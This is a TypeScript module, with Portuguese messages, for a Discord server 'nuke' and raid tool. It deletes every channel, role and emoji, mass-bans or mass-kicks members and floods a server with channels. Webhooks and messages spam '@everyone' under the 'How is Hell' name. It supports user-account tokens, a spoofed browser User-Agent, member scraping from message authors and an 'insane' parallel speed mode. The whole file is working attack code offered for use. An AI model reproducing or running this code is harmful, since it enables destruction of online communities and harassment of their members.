import { discord } from '../../services/discord.service'
import { storage } from '../../services/storage.service'
import { taskManager } from '../../services/task-manager.service'
import { safety } from '../../services/safety.service'
import { logger } from '../../core/logger'
import { stats } from '../../services/stats.service'
import { botGateway } from '../../services/bot-gateway.service'
import { sleep } from '../../utils/helpers'

const API = 'https://discord.com/api/v10'

export const DEFAULT_BOT_TOKEN = process.env.DISCORD_BOT_TOKEN || ''
export const BOT_APPLICATION_ID = '1580282102619054162'
export const BOT_INVITE_URL = `https://discord.com/oauth2/authorize?client_id=${BOT_APPLICATION_ID}&permissions=8&integration_type=0&scope=bot`

const PERM_VIEW_CHANNEL = 1024n
const PERM_SEND_MESSAGES = 2048n
const PERM_LOCK_DENY = (PERM_VIEW_CHANNEL | PERM_SEND_MESSAGES).toString()

export type NukeAction =
  | 'channel-nuke'
  | 'channel-flood-lock'
  | 'webhook-army'
  | 'mass-ban'
  | 'mass-kick'
  | 'role-nuke'
  | 'emoji-nuke'
  | 'guild-nuke'
  | 'guild-raid'

export interface NukeConfig {
  action: NukeAction
  tokenId?: string
  botToken?: string
  useBot?: boolean
  guildId: string
  count?: number
  spamCount?: number
  durationSeconds?: number
  channelNames?: string[]
  message?: string
  webhookName?: string
  reason?: string
  whitelist?: string[]
  newName?: string
  newIcon?: string
  createChannels?: number
  deleteChannels?: boolean
  deleteRoles?: boolean
  deleteEmojis?: boolean
  banMembers?: boolean
  kickMembers?: boolean
  mentionEveryone?: boolean
  parallelism?: number
  channelType?: number
  raidSpeed?: 'safe' | 'fast' | 'insane'
}

interface AuthContext {
  header: string
  label: string
  tokenId?: string
  isBot?: boolean
}

export function buildBotInviteUrl(guildId?: string) {
  if (!guildId) return BOT_INVITE_URL
  return `${BOT_INVITE_URL}&guild_id=${encodeURIComponent(guildId)}&disable_guild_select=true`
}

function resolveAuth(cfg: NukeConfig): AuthContext {
  const settingsBot = storage.getSettings().bot?.token || DEFAULT_BOT_TOKEN
  const botToken = cfg.botToken?.trim() || (cfg.useBot ? settingsBot : '')
  if (botToken) {
    return { header: `Bot ${botToken}`, label: 'bot', isBot: true }
  }

  if (cfg.tokenId) {
    const token = storage.getTokenById(cfg.tokenId)
    if (token?.token) return { header: token.token, label: token.label || 'conta', tokenId: token.id }
  }

  const active = discord.getActiveToken()
  if (active) return { header: active, label: 'conta ativa' }

  throw Object.assign(new Error('Nenhuma credencial disponível (conecte uma conta ou informe um token de bot)'), { statusCode: 400 })
}

const BROWSER_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

async function api(pathname: string, auth: AuthContext, init: RequestInit = {}, attempt = 0): Promise<any> {
  const res = await fetch(`${API}${pathname}`, {
    ...init,
    headers: {
      Authorization: auth.header,
      'Content-Type': 'application/json',
      'User-Agent': BROWSER_UA,
      'X-Discord-Locale': 'pt-BR',
      ...(init.headers || {}),
    },
  })

  if (res.status === 429) {
    const body = await res.json().catch(() => ({}))
    const retry = Number((body as any)?.retry_after ?? 1) * 1000
    if (auth.tokenId) safety.noteRateLimit(auth.tokenId, retry)
    if (attempt < 5) {
      await sleep(Math.min(retry + 250, 20_000))
      return api(pathname, auth, init, attempt + 1)
    }
    throw Object.assign(new Error('Rate limit persistente do Discord'), { statusCode: 429 })
  }

  if (!res.ok) {
    const text = await res.text().catch(() => '')
    if (text.includes('40333') || /internal network error/i.test(text)) {
      throw Object.assign(new Error(
        'O Discord recusou a operação (40333 internal network error). ' +
        'Normalmente isso acontece quando o bot não está nesse servidor ou a conta usada está sinalizada. ' +
        'Adicione o bot pelo botão "Adicionar bot ao servidor", aguarde ele aparecer online e tente novamente.',
      ), { statusCode: 403 })
    }
    if (res.status === 403 && /missing access|50001/i.test(text)) {
      throw Object.assign(new Error(
        'O bot/conta não tem acesso a esse servidor (Missing Access). Confirme se o bot foi adicionado e tem permissão de Administrador.',
      ), { statusCode: 403 })
    }
    throw Object.assign(new Error(`Discord API ${res.status}: ${text.slice(0, 180)}`), { statusCode: res.status })
  }

  if (res.status === 204) return null
  return res.json().catch(() => null)
}

let activeSpeed: NukeConfig['raidSpeed'] = 'safe'

async function pace(auth: AuthContext, speed: NukeConfig['raidSpeed'] = activeSpeed) {
  if (auth.isBot) {
    const base = speed === 'insane' ? 0 : speed === 'fast' ? 25 : 60
    if (base > 0) await sleep(base + Math.random() * base)
    return
  }
  if (speed === 'insane') {
    await sleep(60 + Math.random() * 70)
    return
  }
  if (auth.tokenId) {
    await safety.beforeAction(auth.tokenId)
  } else {
    await sleep(420 + Math.random() * 380)
  }
}

async function runLimited<T>(items: T[], limit: number, worker: (item: T, index: number) => Promise<void>) {
  let cursor = 0
  const size = Math.max(1, Math.min(limit, items.length || 1))
  await Promise.all(Array.from({ length: size }, async () => {
    while (cursor < items.length) {
      const index = cursor++
      await worker(items[index], index)
    }
  }))
}

async function fetchGuild(auth: AuthContext, guildId: string) {
  return api(`/guilds/${guildId}?with_counts=true`, auth) as Promise<any>
}

async function fetchChannels(auth: AuthContext, guildId: string) {
  return api(`/guilds/${guildId}/channels`, auth) as Promise<any[]>
}

async function fetchRoles(auth: AuthContext, guildId: string) {
  return api(`/guilds/${guildId}/roles`, auth) as Promise<any[]>
}

async function fetchEmojis(auth: AuthContext, guildId: string) {
  return api(`/guilds/${guildId}/emojis`, auth) as Promise<any[]>
}

function pickChannelName(names: string[] | undefined, index: number, prefix: string) {
  if (names && names.length > 0) return names[index % names.length].slice(0, 100)
  return `${prefix}-${index + 1}`
}

function normalizeNames(names: string[] | undefined, count: number, fallbackPrefix: string) {
  return Array.from({ length: count }, (_, i) => pickChannelName(names, i, fallbackPrefix))
}

async function createChannel(
  auth: AuthContext,
  guildId: string,
  name: string,
  locked: boolean,
  opts: { type?: number; topic?: string; parentId?: string; position?: number; nsfw?: boolean } = {},
) {
  const type = opts.type ?? 0
  const body: Record<string, unknown> = {
    name,
    type,
    position: opts.position ?? 0,
  }
  if (opts.parentId) body.parent_id = opts.parentId
  if (opts.topic) body.topic = opts.topic
  if (opts.nsfw && type === 0) body.nsfw = true
  if (locked) {
    body.permission_overwrites = [{ id: guildId, type: 0, allow: '0', deny: PERM_LOCK_DENY }]
  }
  return api(`/guilds/${guildId}/channels`, auth, { method: 'POST', body: JSON.stringify(body) })
}

async function deleteChannel(auth: AuthContext, channelId: string) {
  return api(`/channels/${channelId}`, auth, { method: 'DELETE' })
}

async function createWebhook(auth: AuthContext, channelId: string, name: string) {
  return api(`/channels/${channelId}/webhooks`, auth, {
    method: 'POST',
    body: JSON.stringify({ name }),
  })
}

async function sendWebhook(webhook: any, content: string, mentionEveryone = false, attempt = 0): Promise<boolean> {
  if (!webhook?.url) return false
  const res = await fetch(webhook.url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'User-Agent': BROWSER_UA },
    body: JSON.stringify({
      content,
      username: webhook.name || 'How is Hell',
      allowed_mentions: mentionEveryone ? { parse: ['everyone'] } : { parse: [] },
    }),
  })
  if (res.status === 429 && attempt < 3) {
    const body = await res.json().catch(() => ({}))
    const retry = Number((body as any)?.retry_after ?? 1) * 1000
    await sleep(Math.min(retry + 200, 10_000))
    return sendWebhook(webhook, content, mentionEveryone, attempt + 1)
  }
  return res.ok
}

/**
 * Envia mensagem direta em um canal (bot ou conta). Com o bot e permissão de
 * mencionar everyone, o raid marca o servidor inteiro na primeira mensagem.
 */
async function sendChannelMessage(auth: AuthContext, channelId: string, content: string, mentionEveryone = false) {
  return api(`/channels/${channelId}/messages`, auth, {
    method: 'POST',
    body: JSON.stringify({
      content,
      tts: false,
      allowed_mentions: mentionEveryone ? { parse: ['everyone', 'users', 'roles'] } : { parse: [] },
    }),
  })
}

/**
 * Coleta membros em ordem de confiabilidade:
 * 1. cache do gateway (conta conectada)
 * 2. listagem REST (bots / contas com acesso)
 * 3. autores indexados nas mensagens (fallback para contas de usuário)
 */
async function resolveMembers(auth: AuthContext, guildId: string): Promise<Array<{ id: string; username?: string; bot?: boolean }>> {
  if (discord.isConnected()) {
    try {
      const client = discord.getActiveClient()
      const guild = client?.guilds?.cache?.get(guildId)
      if (guild) {
        try {
          await Promise.race([
            guild.members.fetch(),
            new Promise((resolve) => setTimeout(resolve, 12_000)),
          ])
        } catch {}
        const cached = guild.members?.cache
        if (cached?.size) {
          return Array.from(cached.values()).map((m: any) => ({
            id: m.id,
            username: m.user?.username,
            bot: !!m.user?.bot,
          }))
        }
      }
    } catch {}
  }

  try {
    const members = await fetchAllMembers(auth, guildId)
    if (members.length) {
      return members.map((m: any) => ({ id: m.user?.id, username: m.user?.username, bot: !!m.user?.bot })).filter((m) => m.id)
    }
  } catch (err: any) {
    logger.warn('Nuke', `Listagem de membros via REST falhou: ${err.message}`)
  }

  // Fallback: autores de mensagens (funciona com token de usuário)
  try {
    const seen = new Map<string, { id: string; username?: string; bot?: boolean }>()
    const channels = (await fetchChannels(auth, guildId)).filter((c: any) => c.type === 0 || c.type === 5)
    for (const ch of channels.slice(0, 40)) {
      try {
        const msgs = (await api(`/channels/${ch.id}/messages?limit=100`, auth)) as any[]
        for (const m of msgs || []) {
          if (m.author?.id && !m.author.bot) seen.set(m.author.id, { id: m.author.id, username: m.author.username })
        }
      } catch {}
      await sleep(160)
    }
    if (seen.size) return Array.from(seen.values())
  } catch {}

  return []
}

async function fetchAllMembers(auth: AuthContext, guildId: string) {
  const members: any[] = []
  let after = '0'
  for (let page = 0; page < 100; page++) {
    const batch = (await api(`/guilds/${guildId}/members?limit=1000&after=${after}`, auth)) as any[]
    if (!Array.isArray(batch) || batch.length === 0) break
    members.push(...batch)
    after = batch[batch.length - 1].user?.id || after
    if (batch.length < 1000) break
  }
  return members
}

async function runChannelNuke(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const count = Math.max(1, Math.min(cfg.count ?? 50, 500))
  const spamCount = Math.max(0, Math.min(cfg.spamCount ?? 1, 20))
  const message = cfg.message || 'How is Hell'

  const channels = await fetchChannels(auth, cfg.guildId)
  const deletable = channels.filter((c: any) => c.type !== 4)

  let deleted = 0
  for (const channel of deletable) {
    try {
      await deleteChannel(auth, channel.id)
      deleted++
      taskManager.updateProgress(taskId, deleted, deletable.length + count, `Canais deletados: ${deleted}/${deletable.length}`)
    } catch (err: any) {
      logger.warn('Nuke', `Falha ao deletar canal ${channel.id}: ${err.message}`)
    }
    await pace(auth)
  }

  const names = normalizeNames(cfg.channelNames, count, 'nuked')
  const created: any[] = []
  for (let i = 0; i < names.length; i++) {
    try {
      await pace(auth)
      const ch = await createChannel(auth, cfg.guildId, names[i], false)
      created.push(ch)
      taskManager.updateProgress(taskId, deleted + i + 1, deletable.length + names.length, `Criando canais: ${i + 1}/${names.length}`)
    } catch (err: any) {
      logger.warn('Nuke', `Falha ao criar canal ${names[i]}: ${err.message}`)
    }
  }

  let webhooks = 0
  let sends = 0
  for (const ch of created) {
    try {
      const wh = await createWebhook(auth, ch.id, cfg.webhookName || 'How is Hell')
      webhooks++
      for (let s = 0; s < spamCount; s++) {
        if (await sendWebhook(wh, message, cfg.mentionEveryone !== false)) sends++
      }
    } catch (err: any) {
      logger.warn('Nuke', `Falha no webhook de ${ch.id}: ${err.message}`)
    }
  }

  stats.recordAction('nuke', 0, { action: 'channel-nuke', deleted, created: created.length, webhooks })
  logger.success('Nuke', `Canal nuke em ${guild?.name || cfg.guildId}: ${deleted} deletados, ${created.length} criados`)
  return { guildName: guild?.name, deleted, created: created.length, webhooks, sends }
}

async function runChannelFloodLock(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const count = Math.max(1, Math.min(cfg.count ?? 500, 500))
  const names = normalizeNames(cfg.channelNames, count, 'locked')

  const created: any[] = []
  for (let i = 0; i < names.length; i++) {
    try {
      await pace(auth)
      const ch = await createChannel(auth, cfg.guildId, names[i], true)
      created.push(ch)
      taskManager.updateProgress(taskId, i + 1, names.length, `Canais criados e trancados: ${i + 1}/${names.length}`)
    } catch (err: any) {
      logger.warn('Nuke', `Flood lock falhou em ${names[i]}: ${err.message}`)
    }
  }

  stats.recordAction('nuke', 0, { action: 'channel-flood-lock', created: created.length })
  logger.success('Nuke', `Flood & Lock em ${guild?.name || cfg.guildId}: ${created.length} canais`)
  return { guildName: guild?.name, created: created.length }
}

async function runWebhookArmy(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const duration = Math.max(5, Math.min(cfg.durationSeconds ?? 60, 3600))
  const spamCount = Math.max(1, Math.min(cfg.spamCount ?? 3, 20))
  const message = cfg.message || 'How is Hell'
  const webhookName = cfg.webhookName || 'How is Hell'

  const channels = (await fetchChannels(auth, cfg.guildId)).filter((c: any) => c.type === 0)
  const started = Date.now()
  let totalSends = 0
  let recreated = 0

  while (Date.now() - started < duration * 1000) {
    for (const ch of channels) {
      try {
        const hooks = (await api(`/channels/${ch.id}/webhooks`, auth)) as any[]
        if (!hooks || hooks.length === 0) {
          await pace(auth)
          const wh = await createWebhook(auth, ch.id, webhookName)
          if (wh) {
            recreated++
            for (let s = 0; s < spamCount; s++) {
              if (await sendWebhook(wh, message, cfg.mentionEveryone !== false)) totalSends++
            }
          }
        } else {
          for (const wh of hooks) {
            if (!wh.token) continue
            const url = `https://discord.com/api/webhooks/${wh.id}/${wh.token}`
            for (let s = 0; s < spamCount; s++) {
              if (await sendWebhook({ url, name: webhookName }, message, cfg.mentionEveryone !== false)) totalSends++
            }
          }
        }
      } catch (err: any) {
        logger.warn('Nuke', `Webhook army em ${ch.id}: ${err.message}`)
      }
    }

    const elapsed = Math.floor((Date.now() - started) / 1000)
    taskManager.updateProgress(taskId, totalSends, 0, `Webhook army: ${totalSends} envios — ${elapsed}s/${duration}s`)
    await sleep(1500)
  }

  stats.recordAction('nuke', duration, { action: 'webhook-army', sends: totalSends, recreated })
  logger.success('Nuke', `Webhook army finalizado: ${totalSends} envios, ${recreated} webhooks recriados`)
  return { guildName: guild?.name, sends: totalSends, recreated, duration }
}

async function runMassBan(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const whitelist = new Set((cfg.whitelist || []).map((id) => id.trim()).filter(Boolean))
  const reason = cfg.reason || 'How is Hell'

  let selfId: string | null = null
  try {
    const me = await api('/users/@me', auth)
    selfId = me?.id || null
  } catch {}

  taskManager.updateProgress(taskId, 0, 0, 'Coletando membros...')
  const members = await resolveMembers(auth, cfg.guildId)
  const targets = members.filter((m) => {
    if (!m.id) return false
    if (m.id === selfId) return false
    if (m.bot) return false
    if (whitelist.has(m.id)) return false
    return true
  })

  let banned = 0
  let failed = 0
  for (const m of targets) {
    try {
      await pace(auth)
      await api(`/guilds/${cfg.guildId}/bans/${m.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'PUT' })
      banned++
    } catch {
      failed++
    }
    if ((banned + failed) % 3 === 0) {
      taskManager.updateProgress(taskId, banned + failed, targets.length, `Banindo: ${banned} banidos, ${failed} falhas`)
    }
  }

  stats.recordAction('nuke', 0, { action: 'mass-ban', banned, failed })
  logger.success('Nuke', `Mass Ban em ${guild?.name || cfg.guildId}: ${banned} banidos, ${failed} falhas`)
  return { guildName: guild?.name, banned, failed, total: targets.length }
}

async function runMassKick(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const whitelist = new Set((cfg.whitelist || []).map((id) => id.trim()).filter(Boolean))
  const reason = cfg.reason || 'How is Hell'

  let selfId: string | null = null
  try {
    const me = await api('/users/@me', auth)
    selfId = me?.id || null
  } catch {}

  taskManager.updateProgress(taskId, 0, 0, 'Coletando membros...')
  const members = await resolveMembers(auth, cfg.guildId)
  const targets = members.filter((m) => m.id && m.id !== selfId && !m.bot && !whitelist.has(m.id))

  let kicked = 0
  let failed = 0
  for (const m of targets) {
    try {
      await pace(auth)
      await api(`/guilds/${cfg.guildId}/members/${m.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'DELETE' })
      kicked++
    } catch {
      failed++
    }
    if ((kicked + failed) % 3 === 0) {
      taskManager.updateProgress(taskId, kicked + failed, targets.length, `Expulsando: ${kicked} expulsos, ${failed} falhas`)
    }
  }

  stats.recordAction('nuke', 0, { action: 'mass-kick', kicked, failed })
  logger.success('Nuke', `Mass Kick em ${guild?.name || cfg.guildId}: ${kicked} expulsos, ${failed} falhas`)
  return { guildName: guild?.name, kicked, failed, total: targets.length }
}

async function deleteAllRoles(auth: AuthContext, guildId: string, taskId: string) {
  let roles: any[] = []
  try {
    roles = await fetchRoles(auth, guildId)
  } catch {
    return { deleted: 0, failed: 0 }
  }

  const targets = roles.filter((r) => r.id !== guildId && !r.managed && !r.is_premium_subscriber && !r.tags?.bot_id)
  let deleted = 0
  let failed = 0
  for (let i = 0; i < targets.length; i++) {
    try {
      await pace(auth)
      await api(`/guilds/${guildId}/roles/${targets[i].id}`, auth, { method: 'DELETE' })
      deleted++
    } catch {
      failed++
    }
    taskManager.updateProgress(taskId, i + 1, targets.length, `Cargos removidos: ${deleted} (${failed} falhas)`)
  }
  return { deleted, failed }
}

async function deleteAllEmojis(auth: AuthContext, guildId: string, taskId: string) {
  let emojis: any[] = []
  try {
    emojis = await fetchEmojis(auth, guildId)
  } catch {
    return { deleted: 0, failed: 0 }
  }

  let deleted = 0
  let failed = 0
  for (let i = 0; i < emojis.length; i++) {
    try {
      await pace(auth)
      await api(`/guilds/${guildId}/emojis/${emojis[i].id}`, auth, { method: 'DELETE' })
      deleted++
    } catch {
      failed++
    }
    taskManager.updateProgress(taskId, i + 1, emojis.length, `Emojis removidos: ${deleted} (${failed} falhas)`)
  }
  return { deleted, failed }
}

async function renameGuild(auth: AuthContext, guildId: string, name?: string, icon?: string) {
  const body: Record<string, unknown> = {}
  if (name && name.trim()) body.name = name.trim().slice(0, 100)
  if (icon !== undefined) body.icon = icon || null
  if (Object.keys(body).length === 0) return false
  try {
    await api(`/guilds/${guildId}`, auth, { method: 'PATCH', body: JSON.stringify(body) })
    return true
  } catch (err: any) {
    logger.warn('Nuke', `Falha ao renomear servidor: ${err.message}`)
    return false
  }
}

async function runGuildNuke(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const summary: Record<string, unknown> = { guildName: guild?.name }

  taskManager.updateProgress(taskId, 0, 0, 'Renomeando servidor...')
  if (cfg.newName || cfg.newIcon !== undefined) {
    summary.renamed = await renameGuild(auth, cfg.guildId, cfg.newName, cfg.newIcon)
  }

  if (cfg.deleteChannels !== false) {
    const channels = await fetchChannels(auth, cfg.guildId)
    const deletable = channels.filter((c: any) => c.type !== 4)
    let deleted = 0
    for (let i = 0; i < deletable.length; i++) {
      try {
        await pace(auth)
        await deleteChannel(auth, deletable[i].id)
        deleted++
      } catch {}
      taskManager.updateProgress(taskId, i + 1, deletable.length, `Canais deletados: ${deleted}/${deletable.length}`)
    }
    summary.channelsDeleted = deleted
  }

  if (cfg.deleteRoles) {
    taskManager.updateProgress(taskId, 0, 0, 'Removendo cargos...')
    summary.roles = await deleteAllRoles(auth, cfg.guildId, taskId)
  }

  if (cfg.deleteEmojis) {
    taskManager.updateProgress(taskId, 0, 0, 'Removendo emojis...')
    summary.emojis = await deleteAllEmojis(auth, cfg.guildId, taskId)
  }

  const kickOrBan = cfg.banMembers || cfg.kickMembers
  if (kickOrBan) {
    taskManager.updateProgress(taskId, 0, 0, 'Coletando membros...')
    const whitelist = new Set((cfg.whitelist || []).map((id) => id.trim()).filter(Boolean))
    const reason = cfg.reason || 'How is Hell'
    let selfId: string | null = null
    try {
      selfId = (await api('/users/@me', auth))?.id || null
    } catch {}

    const members = await resolveMembers(auth, cfg.guildId)
    const targets = members.filter((m) => m.id && m.id !== selfId && !m.bot && !whitelist.has(m.id))
    let removed = 0
    let failed = 0
    for (const m of targets) {
      try {
        await pace(auth)
        if (cfg.banMembers) {
          await api(`/guilds/${cfg.guildId}/bans/${m.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'PUT' })
        } else {
          await api(`/guilds/${cfg.guildId}/members/${m.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'DELETE' })
        }
        removed++
      } catch {
        failed++
      }
      if ((removed + failed) % 3 === 0) {
        taskManager.updateProgress(taskId, removed + failed, targets.length, `Membros removidos: ${removed} (${failed} falhas)`)
      }
    }
    summary.membersRemoved = removed
    summary.membersFailed = failed
  }

  const createCount = Math.max(0, Math.min(cfg.createChannels ?? 0, 500))
  if (createCount > 0) {
    const names = normalizeNames(cfg.channelNames, createCount, 'hell')
    const created: any[] = []
    for (let i = 0; i < names.length; i++) {
      try {
        await pace(auth)
        const ch = await createChannel(auth, cfg.guildId, names[i], true)
        created.push(ch)
      } catch {}
      taskManager.updateProgress(taskId, i + 1, names.length, `Criando canais trancados: ${i + 1}/${names.length}`)
    }
    summary.channelsCreated = created.length

    const spamCount = Math.max(0, Math.min(cfg.spamCount ?? 0, 20))
    if (spamCount > 0) {
      let sends = 0
      for (const ch of created) {
        try {
          const wh = await createWebhook(auth, ch.id, cfg.webhookName || 'How is Hell')
          for (let s = 0; s < spamCount; s++) {
            if (await sendWebhook(wh, cfg.message || 'How is Hell', cfg.mentionEveryone !== false)) sends++
          }
        } catch {}
      }
      summary.sends = sends
    }
  }

  stats.recordAction('nuke', 0, { action: 'guild-nuke', ...summary as any })
  logger.success('Nuke', `Guild nuke em ${guild?.name || cfg.guildId} concluído`)
  return summary
}

/**
 * Raid total: limpa estrutura, cria canais, marca @everyone e spamma em paralelo.
 * Usa o bot por padrão (identidade de bot + listagem de membros + sem rate limit
 * agressivo), mas aceita conta de usuário como fallback.
 */
async function runGuildRaid(auth: AuthContext, cfg: NukeConfig, taskId: string) {
  const guild = await fetchGuild(auth, cfg.guildId)
  const summary: Record<string, unknown> = { guildName: guild?.name, mode: 'raid', credential: auth.label }
  const speed: NukeConfig['raidSpeed'] = cfg.raidSpeed || (auth.isBot ? 'insane' : 'fast')
  const parallel = Math.max(1, Math.min(cfg.parallelism ?? (auth.isBot ? 10 : 3), 25))
  const mention = cfg.mentionEveryone !== false
  const baseMessage = cfg.message || 'How is Hell dominou este servidor'
  const message = mention && !baseMessage.includes('@everyone') ? `@everyone ${baseMessage}` : baseMessage
  const spamCount = Math.max(1, Math.min(cfg.spamCount ?? 3, 20))

  taskManager.updateProgress(taskId, 0, 0, 'Raid iniciado: preparando servidor...')

  if (cfg.newName || cfg.newIcon !== undefined) {
    summary.renamed = await renameGuild(auth, cfg.guildId, cfg.newName || 'How is Hell', cfg.newIcon)
  }

  if (cfg.deleteChannels !== false) {
    const channels = await fetchChannels(auth, cfg.guildId)
    const deletable = channels.filter((c: any) => c.type !== 4)
    let deleted = 0
    await runLimited(deletable, parallel, async (channel: any) => {
      try {
        await pace(auth, speed)
        await deleteChannel(auth, channel.id)
        deleted++
      } catch {}
    })
    summary.channelsDeleted = deleted
    taskManager.updateProgress(taskId, deleted, deletable.length, `Canais destruídos: ${deleted}/${deletable.length}`)
  }

  if (cfg.deleteRoles) {
    summary.roles = await deleteAllRoles(auth, cfg.guildId, taskId)
  }

  if (cfg.deleteEmojis) {
    summary.emojis = await deleteAllEmojis(auth, cfg.guildId, taskId)
  }

  if (cfg.banMembers || cfg.kickMembers) {
    const whitelist = new Set((cfg.whitelist || []).map((id) => id.trim()).filter(Boolean))
    const reason = cfg.reason || 'How is Hell'
    let selfId: string | null = null
    try {
      selfId = (await api('/users/@me', auth))?.id || null
    } catch {}

    const members = await resolveMembers(auth, cfg.guildId)
    const targets = members.filter((m) => m.id && m.id !== selfId && !m.bot && !whitelist.has(m.id))
    let removed = 0
    let failed = 0
    await runLimited(targets, parallel, async (member) => {
      try {
        await pace(auth, speed)
        if (cfg.banMembers) {
          await api(`/guilds/${cfg.guildId}/bans/${member.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'PUT' })
        } else {
          await api(`/guilds/${cfg.guildId}/members/${member.id}?reason=${encodeURIComponent(reason)}`, auth, { method: 'DELETE' })
        }
        removed++
      } catch {
        failed++
      }
    })
    summary.membersRemoved = removed
    summary.membersFailed = failed
    taskManager.updateProgress(taskId, removed, targets.length, `Membros removidos: ${removed} (${failed} falhas)`)
  }

  const createCount = Math.max(1, Math.min(cfg.createChannels ?? 60, 500))
  const names = normalizeNames(cfg.channelNames, createCount, 'hell')
  const created: any[] = []
  await runLimited(Array.from({ length: createCount }, (_, index) => index), parallel, async (index) => {
    try {
      await pace(auth, speed)
      const channel = await createChannel(auth, cfg.guildId, names[index], false, {
        type: cfg.channelType ?? 0,
        topic: mention ? '@everyone' : 'How is Hell',
      })
      created.push(channel)
    } catch {}
  })
  summary.channelsCreated = created.length
  taskManager.updateProgress(taskId, created.length, createCount, `Canais recriados: ${created.length}/${createCount}`)

  let sends = 0
  await runLimited(created, parallel, async (channel: any) => {
    try {
      let webhook: any = null
      if (!auth.isBot) {
        try { webhook = await createWebhook(auth, channel.id, cfg.webhookName || 'How is Hell') } catch {}
      }
      for (let round = 0; round < spamCount; round++) {
        try {
          await pace(auth, speed)
          if (auth.isBot) {
            await sendChannelMessage(auth, channel.id, message, mention)
          } else if (webhook) {
            await sendWebhook(webhook, message, mention)
          }
          sends++
        } catch {}
      }
    } catch {}
  })
  summary.sends = sends
  summary.mentionEveryone = mention
  summary.parallelism = parallel
  summary.speed = speed

  stats.recordAction('nuke', 0, { action: 'guild-raid', ...(summary as any) })
  logger.success('Nuke', `Raid em ${guild?.name || cfg.guildId}: ${summary.channelsDeleted || 0} canais apagados, ${created.length} criados, ${sends} mensagens`)
  return summary
}

async function preflight(auth: AuthContext, guildId: string) {
  if (!auth.isBot) {
    // Conta de usuário: valida acesso antes de começar para não estourar 40333 no meio da operação.
    try {
      await api(`/guilds/${guildId}`, auth)
    } catch (err: any) {
      if (err?.statusCode === 403 || err?.statusCode === 404) {
        throw Object.assign(new Error(
          'A conta usada não tem acesso a esse servidor. Use o bot (recomendado) ou conecte uma conta que esteja dentro do servidor.',
        ), { statusCode: 403 })
      }
      throw err
    }
    return
  }

  const token = auth.header.replace(/^Bot\s+/i, '')
  // Mantém o bot online no gateway (presença) sem bloquear a operação.
  botGateway.ensure(token).catch(() => {})

  try {
    await api(`/guilds/${guildId}`, auth)
  } catch (err: any) {
    if (err?.statusCode === 403 || err?.statusCode === 404) {
      throw Object.assign(new Error(
        'O bot não está nesse servidor. Clique em "Adicionar bot ao servidor", conclua o convite com a conta dona do servidor e aguarde o bot ficar online.',
      ), { statusCode: 400 })
    }
    throw err
  }
}

function prepareConfig(cfg: NukeConfig) {
  const storedBot = storage.getSettings().bot
  if (cfg.useBot === undefined) {
    cfg.useBot = !cfg.tokenId && (storedBot?.useByDefault ?? true)
  }
  if (cfg.mentionEveryone === undefined) {
    cfg.mentionEveryone = storedBot?.mentionEveryone !== false
  }
  activeSpeed = cfg.raidSpeed || (cfg.useBot ? 'insane' : 'safe')
}

async function executeNuke(cfg: NukeConfig, auth: AuthContext, taskId: string) {
  try {
    let result: Record<string, unknown>
    switch (cfg.action) {
      case 'channel-nuke':
        result = await runChannelNuke(auth, cfg, taskId)
        break
      case 'channel-flood-lock':
        result = await runChannelFloodLock(auth, cfg, taskId)
        break
      case 'webhook-army':
        result = await runWebhookArmy(auth, cfg, taskId)
        break
      case 'mass-ban':
        result = await runMassBan(auth, cfg, taskId)
        break
      case 'mass-kick':
        result = await runMassKick(auth, cfg, taskId)
        break
      case 'role-nuke': {
        const guild = await fetchGuild(auth, cfg.guildId)
        const roles = await deleteAllRoles(auth, cfg.guildId, taskId)
        result = { guildName: guild?.name, ...roles }
        break
      }
      case 'emoji-nuke': {
        const guild = await fetchGuild(auth, cfg.guildId)
        const emojis = await deleteAllEmojis(auth, cfg.guildId, taskId)
        result = { guildName: guild?.name, ...emojis }
        break
      }
      case 'guild-nuke':
        result = await runGuildNuke(auth, cfg, taskId)
        break
      case 'guild-raid':
        result = await runGuildRaid(auth, cfg, taskId)
        break
      default:
        throw Object.assign(new Error('Ação inválida'), { statusCode: 400 })
    }

    taskManager.completeTask(taskId)
    return { taskId, ...result }
  } catch (err: any) {
    taskManager.failTask(taskId, err.message || 'Erro na operação')
    throw err
  }
}

/**
 * Executa o nuke e aguarda o término (usado por scripts/testes).
 */
export async function runNuke(cfg: NukeConfig) {
  prepareConfig(cfg)
  if (!cfg.guildId) throw Object.assign(new Error('guildId é obrigatório'), { statusCode: 400 })
  const auth = resolveAuth(cfg)
  await preflight(auth, cfg.guildId)

  const task = taskManager.createTask('nuke', {
    ...(cfg as unknown as Record<string, unknown>),
    subAction: cfg.action,
    credential: auth.label,
  })
  const controller = taskManager.startTask(task.id)
  if (!controller) throw new Error('Falha ao iniciar task')

  return executeNuke(cfg, auth, task.id)
}

/**
 * Inicia o nuke em segundo plano e responde imediatamente com o taskId.
 * Assim o painel pode trocar de opção/continuar navegando enquanto a ação roda.
 */
export async function startNuke(cfg: NukeConfig) {
  prepareConfig(cfg)
  if (!cfg.guildId) throw Object.assign(new Error('guildId é obrigatório'), { statusCode: 400 })
  const auth = resolveAuth(cfg)
  await preflight(auth, cfg.guildId)

  const task = taskManager.createTask('nuke', {
    ...(cfg as unknown as Record<string, unknown>),
    subAction: cfg.action,
    credential: auth.label,
  })
  const controller = taskManager.startTask(task.id)
  if (!controller) throw new Error('Falha ao iniciar task')

  executeNuke(cfg, auth, task.id).catch((err: any) => {
    logger.warn('Nuke', `Task ${task.id} falhou: ${err?.message || err}`)
  })

  return { taskId: task.id, background: true, credential: auth.label, guildId: cfg.guildId, action: cfg.action }
}

